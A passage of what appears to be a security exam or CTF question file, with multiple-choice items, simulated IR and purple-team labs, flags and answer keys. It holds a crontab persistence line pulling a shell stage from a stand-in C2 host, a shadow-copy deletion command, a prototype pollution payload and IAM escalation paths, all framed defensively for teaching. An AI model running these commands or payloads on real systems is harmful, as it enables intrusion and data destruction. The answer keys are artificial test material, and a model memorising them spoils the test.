        "The check cannot be bypassed without stealing the vendor keystore, so the lane should report the control as effective.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Any integrity check that runs on the client can be neutered on a device the attacker controls — the Frida gadget baked into the repackaged build is precisely the tool for flipping that boolean. The check is still worth shipping (it raises the bar against casual repackaging), but trust decisions belong server-side: Play Integrity verdicts and hardware-backed Keystore attestation chains are verified by the backend, where a hooked client cannot forge the answer. The re-sign option misunderstands PKI (you cannot sign with a key you do not hold), and stripping META-INF merely produces an unsigned package that still fails the digest comparison.",
      },
    },
    // ---- Q75 PRACTICAL: IR triage and root-only summary ----
    {
      idx: 75,
      type: "practical",
      domain: "Defensive Ops",
      points: 30,
      prompt: "PRACTICAL LAB — defensive lane: triage the compromised web host and pull the IOC pack.",
      practical: {
        brief:
          "You are the IR responder on the Kastellan defensive lane. lin-web-05 was caught relaying spam overnight and got isolated; its triage pack is mounted on the DFIR workstation. Reconstruct the initial access and the persistence per the SOP, then recover the IOC token for the debrief from the root-only case summary, per the engagement's evidence policy.",
        task:
          "Triage the auth log and the root crontab per the SOP, decode the persisted C2 URL, and recover the IOC token from the root-only case summary.",
        format: "rtd{snake_case_words}",
        env: {
          host: "dfir-03",
          user: "responder",
          os: "linux",
          motd: "Kastellan IR — triage workstation (simulated)",
          files: {
            "/home/responder/case/auth.log":
              "Jun 13 02:11:03 lin-web-05 sshd[2211]: Failed password for deploy from 203.0.113.66 port 51222 ssh2\n" +
              "Jun 13 02:11:07 lin-web-05 sshd[2211]: Failed password for deploy from 203.0.113.66 port 51230 ssh2\n" +
              "Jun 13 02:11:11 lin-web-05 sshd[2217]: Accepted password for deploy from 203.0.113.66 port 51244 ssh2\n" +
              "Jun 13 02:11:12 lin-web-05 systemd-logind: New session 44 of user deploy.\n" +
              "Jun 13 02:14:58 lin-web-05 sudo:  deploy : TTY=pts/0 ; PWD=/home/deploy ; COMMAND=/bin/bash",
            "/home/responder/case/crontab-root.txt":
              "# root crontab (triage extract)\n" +
              "PATH=/usr/local/bin:/usr/bin:/bin\n" +
              "*/5 * * * * /usr/local/bin/.sysupd -c $(echo 'aHR0cDovL2Nkbi1zeXN1cGQuZXhhbXBsZS9sYW5lL3Bpbmc=' | base64 -d)\n" +
              "# NOTE: this line is absent from the golden-image cron baseline",
            "/home/responder/case/sop.md":
              "IR TRIAGE SOP (defensive lane):\n" +
              "1. Correlate initial access: grep 'Accepted' /home/responder/case/auth.log\n" +
              "2. Review the persistence: cat /home/responder/case/crontab-root.txt\n" +
              "3. Decode the encoded C2 URL from the crontab (paste the blob as the argument):\n" +
              "   base64 -d <blob>\n" +
              "4. The IOC pack for the debrief is in the root-only case summary (evidence policy):\n" +
              "   sudo cat /root/case-summary.md",
            "/home/responder/case/notes.md":
              "triage notes (shift 1):\n" +
              "- lin-web-05: spam relay outbound, isolated 06-13 09:00\n" +
              "- deploy had a weak, reused password (present in the corp leak corpus)\n" +
              "- golden-image cron baseline is clean — the .sysupd entry is new\n" +
              "- don't forget: IOC token for the debrief comes from the case summary",
            "/home/responder/.bash_history":
              "cd /home/responder/case\n" +
              "cat sop.md\n" +
              "grep 'Accepted' auth.log\n" +
              "# next: crontab review, decode the URL, then the case summary",
          },
          commands: {
            "base64 -d":
              "http://cdn-sysupd.example/lane/ping\n" +
              "(C2 check-in URL — recorded as IOC C-114; .sysupd fetches a shell stage from it)",
            "sudo cat /root/case-summary.md":
              "IR CASE SUMMARY — lin-web-05 (authorized assessment copy)\n" +
              "- initial access: password auth as deploy from 203.0.113.66 at 02:11 (weak reused password)\n" +
              "- privilege escalation: passwordless sudo to bash at 02:14 (deploy ALL=(ALL) NOPASSWD)\n" +
              "- persistence: root crontab entry .sysupd every 5 min,\n" +
              "  C2 http://cdn-sysupd.example/lane/ping (IOC C-114)\n" +
              "- IOCs: 203.0.113.66, /usr/local/bin/.sysupd, cron signature above\n" +
              "- IOC TOKEN (for the engagement debrief): rtd{crond_c2_persistence}",
          },
        },
      },
      answer: {
        type: "input", accepted: ["rtd{crond_c2_persistence}"],
        explain:
          "The chain reads straight off the artifacts: two failed then one accepted password for deploy from 203.0.113.66 (a credential-stuffing hit on a reused password), a sudo-to-bash pivot two minutes later, and a brand-new root crontab entry whose base64 blob decodes to the C2 check-in URL — base64 -d on the blob pulled from the crontab completes the persistence analysis. The root-only case summary (sudo per the evidence policy) packages it all with the IOC token for the debrief. Remediation: key-only SSH, no NOPASSWD bash, cron-baseline diffing, and rotation of every credential in the leak corpus.",
      },
    },
    // ---- Q76 prototype pollution gadget ----
    {
      idx: 76,
      type: "mcq",
      domain: "Web Exploitation",
      points: 10,
      prompt:
        "The perks API (Node/Express) merges user JSON into a defaults object:\n\napp.post('/api/prefs', (req, res) => {\n  deepMerge(defaults, req.body);          // recursive: target[k] = source[k]\n  ...\n  if (user.isAdmin) { /* grant tier-2 */ }\n});\n\nYou POST {\"__proto__\": {\"isAdmin\": true}} and the admin branch runs. Why?",
      options: [
        "The merge assigns with target[k] = v, so for k === '__proto__' the assignment writes through the prototype setter and pollutes Object.prototype; every later property read that lacks an OWN 'isAdmin' (like the plain user object) then resolves the polluted value up the prototype chain. JSON.parse alone would not pollute — it creates a plain own data property — the recursive assignment is the bug; the fixes are Object.create(null) targets, Maps, and schema-validated allowlists.",
        "JSON.parse already pollutes Object.prototype from any '__proto__' key it meets, so the merge is irrelevant to the exploit.",
        "The admin branch runs only because 'defaults' was serialized into the response, reflecting the prototype change to the client as well.",
        "This is a Content-Security-Policy failure — without a strict CSP the browser evaluates the injected property.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Prototype pollution needs a WRITE primitive: something that does obj[k] = v with attacker-controlled k, because assignment (unlike JSON.parse's data-property creation) consults the __proto__ setter and swaps the object's prototype. Once Object.prototype carries isAdmin, any authorization check reading an absent property inherits true — the gadget (here a branch on user.isAdmin) turns the pollution into privilege. Node 18+ mitigates the most direct paths, but userland merge utilities remain the classic sink; denylist __proto__/constructor or validate against a schema before merging.",
      },
    },
    // ---- Q77 IAM privilege escalation paths ----
    {
      idx: 77,
      type: "multi",
      domain: "Cloud & Container",
      points: 10,
      prompt:
        "You hold the over-scoped ci-runner IAM user in the Kastellan AWS account and want admin. Which THREE of these are documented privilege-escalation paths you could actually take?",
      options: [
        "iam:CreateAccessKey against a privileged user — minting a long-term access key for an admin account is escalation by definition.",
        "iam:AttachUserPolicy with AdministratorAccess attached to your own user.",
        "iam:UpdateAssumeRolePolicy on a powerful role combined with sts:AssumeRole — rewriting the trust policy to admit your principal.",
        "s3:PutBucketPolicy on a data bucket — bucket policies can grant object access but never escalate IAM privileges.",
        "cloudtrail:StopLogging — it silences the audit trail but grants no new privileges.",
      ],
      answer: {
        type: 'multi', idxs: [0, 1, 2],
        explain:
          "All three correct options come from the classic IAM privilege-escalation research (the Rhino Security Labs matrix): they turn one over-scoped permission into full administrative control, either by impersonating an admin (CreateAccessKey), self-granting policy (AttachUserPolicy), or rewriting a role's trust boundary (UpdateAssumeRolePolicy + AssumeRole). The two distractors are real security issues — data exposure and anti-forensics respectively — but neither changes WHO you are in the account, which is what escalation means. The defensive takeaway is least-privilege CI roles with permissions boundaries that block self-modification.",
      },
    },
    // ---- Q78 malfind injected memory ----
    {
      idx: 78,
      type: "mcq",
      domain: "Defensive Ops",
      points: 10,
      prompt:
        "Memory image from a suspect workstation, Volatility 3:\n\nVolatility 3 Framework 2.7.0\n...\nPID: 1204  spoolsv.exe\nVAD: 0x230a000000  protection: PAGE_EXECUTE_READWRITE  tag: VadS\n0x230a000000  4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00  MZ......\n...\nMalfind: 3 suspicious regions in this process\n\nWhat does this finding mean, and what is the next action?",
      options: [
        "Private, file-less, executable memory containing a PE header inside spoolsv.exe — the classic signature of injected executable code (T1055): dump the regions (malfind --dump / vaddump) for malware analysis, treat the process as compromised, and reconstruct how the code arrived (parent process, service abuse, LOLBin in the timeline).",
        "Expected spooler behavior — print drivers routinely map executable driver code as private RWX regions with PE headers, so this is baseline noise.",
        "A .NET JIT region — the CLR allocates RWX memory for hot methods in any process hosting managed code, and spoolsv is a common CLR host.",
        "Pagefile-compression residue — the MZ bytes are stale leftovers from a previously loaded but already-exited process sharing the physical page.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "malfind flags exactly this triad: a VAD that is private (no backing file) and executable (RWX — itself anomalous, since DEP-era allocations should be W^X), containing data that begins with an MZ/PE header. Legitimate module loads map files; JIT heaps belong to managed hosts (spoolsv is not one) and don't present clean PE images. The responder's move is to dump the region and pivot on its contents — the injected blob is usually the implant's stage, and its C2 config is the containment lead. This is the memory-forensics counterpart of the EDR story in the LSASS question, and it works even when on-disk tooling was never present.",
      },
    },
    // ---- Q79 SCENARIO: BloodHound common pivot node ----
    {
      idx: 79,
      type: "scenario",
      domain: "Network & AD",
      points: 20,
      prompt: "HANDS-ON — Find the single object whose re-modeling breaks every attack path in the dump.",
      scenario: {
        brief:
          "The red lane demonstrated two attack paths from a compromised helpdesk user to Domain Admins. The identity team can fund ONE structural change. You have the two shortest paths from BloodHound and the remediation shortlist under consideration.",
        artifacts: [
          {
            name: "BloodHound shortest paths (J.BLOCH → DOMAIN ADMINS)",
            body:
              "PATH 1 (4 hops):\n" +
              "  J.BLOCH --MemberOf--> HELPDESK_ANALYSTS\n" +
              "  HELPDESK_ANALYSTS --ForceChangePassword--> S.ESTEBAN\n" +
              "  S.ESTEBAN --MemberOf--> DOMAIN ADMINS\n" +
              "\n" +
              "PATH 2 (5 hops):\n" +
              "  J.BLOCH --MemberOf--> HELPDESK_ANALYSTS\n" +
              "  HELPDESK_ANALYSTS --GenericAll--> WS-FIN-07$\n" +
              "  WS-FIN-07$ --AdminTo--> E.VOSS\n" +
              "  E.VOSS --MemberOf--> DOMAIN ADMINS",
          },
          {
            name: "remediation shortlist + context",
            body:
              "(a) Remove the ForceChangePassword right over S.ESTEBAN\n" +
              "(b) Decommission/re-model the HELPDESK_ANALYSTS group (tiering violation)\n" +
              "(c) Apply logon-script restrictions to WS-FIN-07\n" +
              "(d) Reset J.BLOCH's password\n" +
              "\n" +
              "context: HELPDESK_ANALYSTS has 42 members, created 2019 for tier-1 support;\n" +
              "S.ESTEBAN is a DA 'for emergencies' per the 2022 exception record.",
          },
        ],
        task:
          "Name the single security group that BOTH paths pivot through — the one object whose elimination (option b) breaks the entire dump.",
        format: "Group name.",
      },
      answer: {
        type: "input", accepted: ["HELPDESK_ANALYSTS", "helpdesk_analysts", "HELPDESK ANALYSTS", "helpdesk analysts"],
        explain:
          "Both paths share the same first hop: J.BLOCH's membership in HELPDESK_ANALYSTS, which holds ForceChangePassword over a DA-adjacent user AND GenericAll over a workstation whose session an admin uses — a textbook tier-0 violation baked into a 42-member group. Killing the group (option b) breaks every path at hop one for all 42 members; the surgical options only trim branches — removing (a) leaves path 2 intact, restricting (c) leaves path 1 intact, and resetting J.BLOCH's password changes nothing because the rights live with the GROUP, not the user. That is the core BloodHound lesson: remediate the graph structure, not the sample path.",
      },
    },
    // ---- Q80 QR phishing gateway evasion ----
    {
      idx: 80,
      type: "mcq",
      domain: "Social Engineering",
      points: 10,
      prompt:
        "The secure-email gateway log for the wave that beat the filters:\n\nSCAN invoice-06-2025.pdf → 0 URLs, 0 attachments flagged → DELIVER\n\nThe PDF's QR code pointed at a lookalike SSO page on a fresh domain; users scanned with phone cameras — no URL bar, no preview — and entered credentials. Why did the URL defenses miss it, and what is the proportionate control?",
      options: [
        "The destination lived inside a rendered image, so link extraction, URL reputation and detonation had nothing to analyze; proportionate controls are QR-aware mail scanning (decode + reputation the embedded URL like any link), training that a QR IS a link, and mobile-context protections — since the phone's browser lacks the corporate indicators users rely on desktop.",
        "QR payloads are encrypted by design, and the gateway cannot decrypt them without the user's device key.",
        "The gateway failed because the QR resolved to an RFC1918 address that the corporate proxy whitelists as internal.",
        "S/MIME-signing all vendor invoices would have prevented delivery, since gateways verify signatures before content scanning.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Every URL control in the mail path works on text: extract links, check reputation, detonate. A QR image hides the URL from all three while remaining trivially machine-readable for the human who scans it — a gap between the scanner and the sandbox, and the phone context strips the visual cues (URL bar, corporate badge) that usually tip users off. The fix is to extend the same pipeline to decoded QR contents, not to treat QR as exotic: OCR/decode in the gateway, reputation-check the target, and teach users that photographing a code is clicking a link.",
      },
    },
    // ---- Q81 VBA stomping ----
    {
      idx: 81,
      type: "mcq",
      domain: "Binary & RE",
      points: 10,
      prompt:
        "A .docm from the phish wave shows benign macro source everywhere you look:\n\nolevba invoice-06-2025.docm\nVBA MACRO ThisDocument\n' maintenance stub — macros disabled 2025-05-02\nSub Document_Open()\nEnd Sub\n\nYet the sandbox pcap shows powershell.exe spawning from WINWORD.EXE seconds after open. The macro you need is not in the source. What happened, and how do you recover what actually ran?",
      options: [
        "VBA stomping — the compressed source streams were replaced with a stub while the compiled p-code (PerformanceCache) kept the original logic, and Word executes the matching p-code when the VBA version aligns; recover the executed module from the p-code with pcodedmp (or pcode2code) instead of trusting the source stream.",
        "Remote template injection — the real macro is fetched from a DOTM over SMB at open time, so blocking outbound SMB to the workstation VLAN finds the payload.",
        "The document used an Excel 4.0 (XLM) macro sheet, which olevba does not parse in its default mode.",
        "The VBA project is password-protected, and olevba is showing only the pre-authentication stub module.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "A VBA project ships two representations: the compressed source and the compiled p-code, and Word will run the p-code when its version stamp matches the host — stomping corrupts or replaces the source while leaving the malicious compiled form intact, so source-based analysis sees a harmless stub. pcodedmp extracts the p-code streams and decompiles them back to executable logic, which is the ground truth for what Document_Open actually did. Detection guidance follows directly: alert on documents whose source and p-code semantics diverge, and detonate with behavior capture rather than trusting static macro text.",
      },
    },
    // ---- Q82 SCENARIO: loader C2 config decode ----
    {
      idx: 82,
      type: "scenario",
      domain: "Binary & RE",
      points: 20,
      prompt: "HANDS-ON — Recover the loader's beacon target from its extracted config.",
      scenario: {
        brief:
          "The malware lane pulled a .NET loader off a Kastellan endpoint (sample 7f3a). The config resource and the decompiled staging logic are below. The lane lead wants the beacon hostname for sinkholing.",
        artifacts: [
          {
            name: "config resource 'cfg' (24 bytes, hex dump)",
            body:
              "65 6c 70 6d 61 78 65 2e 6e 61 69 64 69 72 65 6d\n" +
              "2e 65 74 61 67 2d 32 63",
          },
          {
            name: "decompiled staging logic (dnSpy excerpt)",
            body:
              "byte[] raw = Properties.Resources.cfg;              // 24 bytes\n" +
              "string stage1 = Encoding.ASCII.GetString(raw);       // decode bytes\n" +
              "char[] rev   = stage1.ToCharArray();\n" +
              "Array.Reverse(rev);                                 // loader's twist\n" +
              "string beacon = new string(rev);                    // stage 2: the target\n" +
              "Beacon(beacon, 443);",
          },
        ],
        task:
          "Apply the loader's staging (ASCII decode, then reverse) to the config bytes and provide the beacon hostname it contacts.",
        format: "Hostname (FQDN).",
      },
      answer: {
        type: "input", accepted: ["c2-gate.meridian.example"],
        explain:
          "The hex decodes straight to ASCII — 'elpmaxe.nairem.etag-2c' — and the decompiled staging shows the loader's only twist: it reverses that string before use, so the beacon target is c2-gate.meridian.example. This is exactly how implant configs are recovered in practice: extract the resource, apply the (usually trivial) obfuscation the disassembly reveals, and hand the result to the sinkhole and proxy blocklists. Note the operational detail — 443/TCP for the beacon, so the egress allowlist will not save you; the hostname is the actionable IOC.",
      },
    },
    // ---- Q83 Thunderspy DMA evil maid ----
    {
      idx: 83,
      type: "mcq",
      domain: "Wireless & Physical",
      points: 10,
      prompt:
        "Physical-lane target: a BitLocker laptop (TPM-only protector, Thunderbolt 3 port, controller security level 'user' per the BIOS). The RoE allows an evil-maid window of a few minutes. The Thunderspy research showed the port's security levels are enforced by an unauthenticated controller identity stored in SPI flash. What does that enable, and what is the honest mitigation statement?",
      options: [
        "An attacker with brief physical access can reprogram or clone the controller identity (via the port itself) to gain DMA and read memory of the locked machine — lifting the BitLocker key from RAM. Kernel DMA Protection (Windows 1803+) only covers devices enumerated after boot, so pre-boot and evil-maid SPI tampering needs pre-boot authentication (PIN + TPM), Thunderbolt/boot-time DMA disablement, and firmware updates.",
        "Thunderbolt requires the OS login to authorize any DMA transaction, so a locked machine is immune and no mitigation is needed.",
        "Setting a BIOS supervisor password prevents all SPI flash writes, which closes the attack entirely.",
        "The attack requires desoldering the TPM to extract the BitLocker key, which cannot happen inside the RoE window.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Thunderspy's core finding is that the Thunderbolt security model trusted a controller identity that was never authenticated — the identity lives in SPI flash, and an attacker who can touch the machine can rewrite it (or clone a legitimate controller's identity), after which the port grants DMA to the locked OS and memory — including the BitLocker volume key held in RAM — falls to a bus-level read. Kernel DMA Protection is a real control but a scoped one: it gates hot-plugged Thunderbolt devices after the OS boots, not firmware-level attacks that precede it. The pragmatic fix stack is pre-boot authentication (so the key never sits in RAM while locked), disabling Thunderbolt/USB4 DMA for unauthenticated use, and treating a few minutes of physical access as full compromise.",
      },
    },
    // ---- Q84 runc container escape ----
    {
      idx: 84,
      type: "mcq",
      domain: "Cloud & Container",
      points: 10,
      prompt:
        "Escape opportunity on a client host:\n\n$ docker version\nServer: 18.09.1 (runc 1.0-rc5)\n\nYou have arbitrary code execution as root INSIDE an unprivileged container. CVE-2019-5736 is the escape — how does it actually work?",
      options: [
        "You replace the container's /bin/sh with code that opens /proc/self/exe for writing; when an admin (or orchestration) then runs docker exec against your container, host runc executes that 'shell' — and during that execution /proc/self/exe resolves to the HOST's runc binary — so your code overwrites it, and the next runc invocation on the host runs your payload as host root. Fix: patch runc/Docker, and avoid exec-ing into untrusted containers.",
        "It exploits a kernel namespace flaw: unprivileged containers can mount the host filesystem by writing to /proc/sys/kernel/core_pattern.",
        "It requires a privileged container, because only privileged containers can open host block devices for raw writes.",
        "It is a Windows-container escape via the Hyper-V guest services interface and does not apply to Linux hosts.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The elegance of CVE-2019-5736 is that it needs no kernel bug and no privileged container: it abuses the fact that when runc executes the container's interpreter, /proc/self/exe points back at the host's own runc binary, and the container's root can open it for writing during that window. Overwriting the host runtime means the NEXT container start executes attacker code as host root — the escape is one invocation later, which is why orchestration platforms that exec into arbitrary containers amplified it so badly. The core_pattern option is the dirty-pipe-adjacent class (host-file write primitives), and both wrong options miss that the vulnerability specifically targeted unprivileged, default-configured containers.",
      },
    },
    // ---- Q85 PRACTICAL: purple detection validation ----
    {
      idx: 85,
      type: "practical",
      domain: "Purple Ops",
      points: 30,
      prompt: "PRACTICAL LAB — purple lane: validate the Sigma rule end to end and pull the marker from the fired alert.",
      practical: {
        brief:
          "You are running purple exercise 14 for the Kastellan SOC: the team wrote a new Sigma rule for destructive shadow-copy deletion and wants it validated against real telemetry — rule syntax, an Atomic Red Team emulation of the technique, and the alert the run produces on the SIEM collector. The exercise box has the rule, the SOP and the plan; the alerts land on the collector.",
        task:
          "Validate the staged Sigma rule and run the T1490 emulation per the SOP, pivot to the SIEM collector over SSH, and recover the validation marker from the alert your run produced.",
        format: "rtd{snake_case_words}",
        env: {
          host: "purple-ops-01",
          user: "operator",
          os: "linux",
          motd: "Kastellan purple lane — exercise box (simulated)",
          files: {
            "/home/operator/purple/sop.md":
              "PURPLE EXERCISE SOP (detection validation, run 14):\n" +
              "1. Syntax-check the staged rule:\n" +
              "   sigma check rules/vssadmin-delete-shadows.yml\n" +
              "2. Execute the emulation against target WKS-22:\n" +
              "   Invoke-AtomicTest T1490\n" +
              "3. Alerts forward to the SIEM collector. Pivot from this box:\n" +
              "   ssh analyst@siem-01.internal\n" +
              "4. Today's alerts land under /opt/siem/alerts/2025-06-14.",
            "/home/operator/purple/rules/vssadmin-delete-shadows.yml":
              "title: Vssadmin Shadow Copy Deletion\n" +
              "description: Detects deletion of volume shadow copies (ransomware prep)\n" +
              "status: experimental\n" +
              "logsource:\n" +
              "    category: process_creation\n" +
              "    product: windows\n" +
              "detection:\n" +
              "    selection:\n" +
              "        Image|endswith: '\\vssadmin.exe'\n" +
              "        CommandLine|contains: 'delete shadows'\n" +
              "    condition: selection\n" +
              "level: high\n" +
              "tags: [attack.impact, attack.t1490]",
            "/home/operator/purple/exercise-plan.md":
              "run 14 plan:\n" +
              "- technique: T1490 Inhibit System Recovery\n" +
              "- rule: vssadmin-delete-shadows.yml (draft)\n" +
              "- goal: the alert must fire from real telemetry — no synthetic event injection\n" +
              "- the validation marker is logged alongside the fired alert (SIEM side)",
            "/home/operator/.bash_history":
              "cd /home/operator/purple\n" +
              "cat sop.md exercise-plan.md\n" +
              "# next: sigma check, emulation run, then the SIEM pivot",
          },
          commands: {
            "sigma check":
              "Checking Sigma rule: rules/vssadmin-delete-shadows.yml\n" +
              "\n" +
              "[*] Rule is VALID\n" +
              "    title:      Vssadmin Shadow Copy Deletion\n" +
              "    logsource:  windows / process_creation\n" +
              "    level:      high\n" +
              "    tags:       attack.impact, attack.t1490\n" +
              "    1 selection, 2 field conditions — syntax OK, pipeline OK\n" +
              "\n" +
              "1 rule checked, 1 valid, 0 errors.",
            "Invoke-AtomicTest":
              "[*] Atomic Test T1490 — Inhibit System Recovery\n" +
              "    test 1: vssadmin Delete Shadows ALL\n" +
              "    target: WKS-22 (reachable via the exercise agent)\n" +
              "\n" +
              "[.] executing on WKS-22 (simulation mode — no real volumes harmed):\n" +
              "    CommandLine: vssadmin.exe delete shadows /all /quiet\n" +
              "    exit: 0\n" +
              "\n" +
              "[.] process_creation telemetry shipped to collector siem-01.internal\n" +
              "    (EID 4688 + Sysmon 1)\n" +
              "[.] test complete — validate the alert on the SIEM side",
          },
          systems: [
            {
              host: "siem-01.internal",
              user: "analyst",
              os: "linux",
              motd: "Kastellan SOC — SIEM collector (simulated)",
              files: {
                "/opt/siem/alerts/README.md":
                  "alerts lane (collector)\n" +
                  "- alerts land in per-day directories (./2025-06-14/)\n" +
                  "- rule metadata is preserved inside each alert JSON",
                "/opt/siem/alerts/2025-06-14/alert-t1490.json":
                  "{\n" +
                  "  \"@timestamp\": \"2025-06-14T10:41:58Z\",\n" +
                  "  \"rule\": \"vssadmin-delete-shadows\",\n" +
                  "  \"severity\": \"high\",\n" +
                  "  \"host\": \"WKS-22\",\n" +
                  "  \"event\": { \"code\": 4688, \"image\": \"C:\\\\Windows\\\\System32\\\\vssadmin.exe\",\n" +
                  "             \"commandline\": \"vssadmin.exe delete shadows /all /quiet\" },\n" +
                  "  \"tags\": [ \"attack.impact\", \"attack.t1490\" ],\n" +
                  "  \"purple_run\": 14,\n" +
                  "  \"validation_marker\": \"rtd{purple_detection_validated}\"\n" +
                  "}",
                "/opt/siem/alerts/2025-06-14/alert-4688-baseline.json":
                  "{\n" +
                  "  \"@timestamp\": \"2025-06-14T10:18:03Z\",\n" +
                  "  \"rule\": \"baseline-process-noise\",\n" +
                  "  \"host\": \"WKS-22\",\n" +
                  "  \"event\": { \"code\": 4688, \"image\": \"C:\\\\Windows\\\\System32\\\\RuntimeBroker.exe\" }\n" +
                  "}",
              },
            },
          ],
        },
      },
      answer: {
        type: "input", accepted: ["rtd{purple_detection_validated}"],
        explain:
          "This is the purple loop in miniature: `sigma check` proves the detection is syntactically sound and machine-readable; Invoke-AtomicTest executes T1490 against the target so REAL process-creation telemetry flows to the collector; and the pivot to the SIEM closes the loop — the alert JSON shows the rule firing on vssadmin.exe delete shadows with the validation marker attached. A detection that has not survived this end-to-end run is a hypothesis, not a control — which is precisely the finding the exercise report will carry to the detection-engineering backlog.",
      },
    },
    // ---- Q86 SBOM governance ----
    {
      idx: 86,
      type: "mcq",
      domain: "Leadership & GRC",
      points: 10,
      prompt:
        "Board follow-up after Log4Shell: 'we could not answer which systems shipped Log4j — never again.' The GRC team drafts controls. Which one actually answers the question the board asked?",
      options: [
        "Mandate SBOMs (CycloneDX or SPDX) for every procured and built component as a release gate, stored centrally, continuously matched against new CVE advisories — Log4Shell was an inventory failure before it was a patching failure, and you cannot remediate what you never enumerated.",
        "Ban open-source dependencies in favor of commercially licensed libraries with vendor support contracts.",
        "Commission an annual infrastructure penetration test that includes a library-version check on sampled hosts.",
        "Secure contractual audit rights with vendors, kept on file and exercised only after the next incident.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The board's question was inventory ('which systems ship Log4j'), and only a continuously-maintained SBOM estate answers it — CVE drop days become database queries instead of archaeology across teams. The open-source ban mistakes the failure mode (commercial packages shipped Log4j too, and bans drive usage underground), the annual pentest samples point-in-time state and misses internal builds, and audit rights are a deterrence tool that produces findings after deployment, not an enumeration capability. GRC's leverage here is procurement and release gates: no SBOM, no ship.",
      },
    },
    // ---- Q87 helpdesk vishing hardening ----
    {
      idx: 87,
      type: "multi",
      domain: "Social Engineering",
      points: 10,
      prompt:
        "The vishing lane beat the service desk once this engagement. Which THREE controls belong in the desk's hardened runbook?",
      options: [
        "Callback verification — for any credential or MFA reset, the agent ends the call and dials the number on file (never a caller-supplied number), and logs that the callback happened.",
        "Identity proofing with dynamic, non-breachable data — e.g. a ticket the user opened this week or a manager code word — instead of static facts like employee ID or mother's maiden name that circulate in breach dumps.",
        "Positive scripting and escalation — agents are trained that urgency and authority pressure are attack signals, denials are rewarded, and every failed or refused verification is logged and reported.",
        "Trust caller ID (CNAM) — spoofed external numbers are reliably flagged by modern carrier networks.",
        "Treat calls arriving on internal extensions as pre-verified, because internal extensions cannot be spoofed.",
      ],
      answer: {
        type: 'multi', idxs: [0, 1, 2],
        explain:
          "The three correct controls break the vishing preconditions: the callback destroys the attacker's control of the channel, dynamic proofing removes the breached-static-data guessing game, and positive scripting makes pressure itself a tripwire instead of a lever. Caller ID is unauthenticated signaling metadata (trivially spoofed, external AND internal presentations), which also kills the internal-extension option — PBX trunks and number presentation can be manipulated, so 'the extension looked internal' is exactly the trust the lane exploited.",
      },
    },
    // ---- Q88 hardware-backed integrity ----
    {
      idx: 88,
      type: "mcq",
      domain: "Mobile",
      points: 10,
      prompt:
        "The banking client wants its backend to reject rooted or repackaged Android builds. Which mechanism provides the strongest server-verifiable signal?",
      options: [
        "Hardware-backed Android Keystore attestation (and Play Integrity verdicts built on it): generate the app's key inside secure hardware; the attestation certificate chain roots at a Google hardware attestation root and carries verified-boot state and root-of-trust claims that the SERVER verifies — a compromised client cannot forge the hardware signature, only refuse to ask.",
        "Client-side root detection — enumerating su binaries, Magisk paths and root-capable system properties — is sufficient because an attacker cannot alter a compiled application.",
        "Certificate pinning proves device integrity, since only an unmodified build can complete a pinned connection.",
        "The legacy SafetyNet basicIntegrity boolean is a standalone cryptographic proof of no tampering and requires no server-side verification logic.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The question is where the trust decision lives: anything the client asserts can be hooked on a controlled device, so the only durable signal is one whose proof the server verifies against hardware — Keystore attestation chains (checked against Google's attestation root, reading the verified-boot extension) and Play Integrity verdicts fetched by the backend. Pinning proves transport integrity, not build integrity — a repackaged app can pin just fine — and root detection raises cost without bounding a determined attacker. The one thing attestation cannot stop is a legitimate device whose owner is complicit, which is why risk engines layer behavior on top.",
      },
    },
    // ---- Q89 SCENARIO: cloned badge correlation ----
    {
      idx: 89,
      type: "scenario",
      domain: "Wireless & Physical",
      points: 20,
      prompt: "HANDS-ON — Identify the cloned credential behind the loading-dock entry.",
      scenario: {
        brief:
          "Overnight entry at the Kastellan loading dock. You have the reader log for the night, the badge administration log, and the physical lane's notes on the door hardware. Attribute the cloned credential.",
        artifacts: [
          {
            name: "loading dock reader LD-2 log (night of 06-12/13)",
            body:
              "06-12 23:58:10  BADGE OK      uid 0x1A-5C33  door LD-2  (night crew)\n" +
              "06-13 02:29:41  BADGE ERROR   parity fail, uid 0x1A-4471  (retry 1 of 2)\n" +
              "06-13 02:29:53  BADGE ERROR   parity fail, uid 0x1A-4471  (retry 2 of 2)\n" +
              "06-13 02:31:07  DOOR OPEN     reed switch, unverified (no badge read)\n" +
              "06-13 02:33:52  DOOR CLOSED",
          },
          {
            name: "badge administration log (excerpt)",
            body:
              "CR-0417  contractor — Vantage Facilities  uid 0x1A-4471  issued 2024-08-02\n" +
              "         reported LOST 06-12 17:42 (phone intake, ticket SD-9902)\n" +
              "         deactivated 06-13 09:15\n" +
              "CR-1188  night crew — Kastellan             uid 0x1A-5C33  active",
          },
          {
            name: "physical lane hardware notes",
            body:
              "LD-2: 125kHz prox badge + Wiegand 26-bit uplink, facility code 0x1A\n" +
              "no cryptographic challenge — badge contents can be read and emulated\n" +
              "reed switch on the door frame reports mechanical open state (no badge proof)\n" +
              "door camera: scheduled offline for the dock lighting retrofit (known gap)",
          },
        ],
        task:
          "Provide the badge ID (the administrative record, not the UID) of the credential whose clone was being replayed at 02:29.",
        format: "Badge ID.",
      },
      answer: {
        type: "input", accepted: ["CR-0417", "cr-0417"],
        explain:
          "The join is two artifacts wide: the reader logged two parity-failed reads of uid 0x1A-4471 at 02:29, and the badge administration log maps that UID to CR-0417 — a contractor credential reported lost at 17:42 the previous evening and not deactivated until 09:15 the next morning. Marginal parity failures are the signature of an emulated clone (weak field, imperfect timing), and the mechanical open two minutes later is consistent with the same actor giving up on the reader and using the door directly. The control failures are the finding: a 15-hour window between loss-report and deactivation, a prox technology with no challenge-response, and a camera gap the retrofit schedule had already documented.",
      },
    },
    // ---- Q90 RBCD takeover ----
    {
      idx: 90,
      type: "mcq",
      domain: "Network & AD",
      points: 10,
      prompt:
